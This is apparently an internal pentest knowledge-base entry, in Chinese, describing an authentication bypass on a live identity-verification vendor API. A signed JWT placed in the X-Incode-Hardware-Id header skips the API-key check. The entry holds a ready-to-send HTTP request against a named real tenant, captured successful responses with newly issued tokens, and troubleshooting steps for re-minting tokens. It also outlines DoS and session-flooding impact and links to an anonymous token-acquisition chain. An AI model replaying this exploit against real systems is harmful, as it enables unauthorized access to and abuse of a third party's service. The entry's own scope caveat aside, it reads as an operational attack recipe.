# INCODE saas-api：X-Incode-Hardware-Id 分支绕过 x-api-key 网关

## 结论
`saaS-api.incodesmile.com` 的 `/0/omni/*` 接口有两套认证分支：
- 无 `X-Incode-Hardware-Id` → 走 x-api-key 分支，缺失/错误一律 `400 {"status":404,"message":"BadRequestException: Incorrect apiKey"}`
- 带 `X-Incode-Hardware-Id` → 走设备凭据分支，**只校验该头里 JWT 的签名**，通过即放行

因此任意一枚签名有效的 INCODE ACCESS JWT（例如由匿名找回链 t 对任意真实用户签发、90 天有效）就是一把不需要 apiKey 的钥匙。

## 复现

前置：一枚 ACCESS JWT；目标租户 clientId（本例 brubankar545）；出网可达。

```http
POST /0/omni/start HTTP/2
Host: saas-api.incodesmile.com
content-type: application/json
api-version: 1.0
X-Incode-Hardware-Id: <ACCESS JWT>

{}
```

成功回显（实测）：

```http
HTTP/2 200
content-length: 1095
{"interviewId":"6af3fca16880e83aec40cce0","token":"eyJraWQiOiJUQTdyVEd0...","interviewCode":"9KEY2E","clientId":"brubankar545","env":"saas","existingSession":false,"idCaptureTimeout":25,...}
```

返回的 `token` 是新签发的 ACCESS JWT（role=ACCESS, exp ≈ +90d）。连发 4 次全部 200，`interviewId`/`interviewCode` 每次不同（6af3fca4eb7ac8d50ca1aaa4/QETBWS、6af3fca7ca788e882c3fce09/NN39KK …），即每次创建一个新 interview。

## 三态对照（证明不是“本来就不鉴权”）

| 请求 | 回显 | 说明 |
|---|---|---|
| 同请求去掉 `X-Incode-Hardware-Id` | `HTTP/2 400` `{"status":404,"message":"BadRequestException: Incorrect apiKey"}` | x-api-key 门确实存在 |
| `X-Incode-Hardware-Id: <随机字符串>` | `HTTP/2 401`，0B | 头存在即切分支，但解析失败 |
| `X-Incode-Hardware-Id: <JWT 末 6 位改 AAAAAA>` | `HTTP/2 401`，0B | 校验的是签名，不只是格式 |

## JWT 形状（便于自查）
PS256 签名，payload 含 `role=ACCESS`、`T=I`、`exp`（≈90 天），约 730 字符。

## 影响
- 无 apiKey 即可在目标租户上无限创建 interview 会话 → 供应商侧 JWT 有了真实消费面。
- 每条 interview 都会消耗租户配额/生成会话，可作为轻量 DoS 或后续人脸流程（/0/omni/*）的入口。
- 注意 `saas-api.incodesmile.com` 属第三方供应商域：授权范围只覆盖客户域名时要标注。

## 失败排查
1. 401 空 body → JWT 失效/签名不匹配/role 不对；重新铸一枚（见匿名找回链）。
2. 400 Incorrect apiKey → `X-Incode-Hardware-Id` 没发出去（大小写、被代理吞头、HTTP/1.1 vs h2 差异）。
3. 200 但 clientId 非预期 → JWT 与租户不匹配，换目标租户的 JWT。

## 关联
- 前置取 JWT：kb `brubank-endpoint1-匿名找回下发-incode-访问-jwt-incode_session-流-找回`
- 边界背景（自有面无消费点）：kb `brubank-匿名找回链下发的-incode-access-jwt-在自有面无消费点-范围边界`
- 过程脚本：/opt/artex/data/tasks/13/i32644/omni.py（m1/m2/m3.py 为矩阵与头部分型）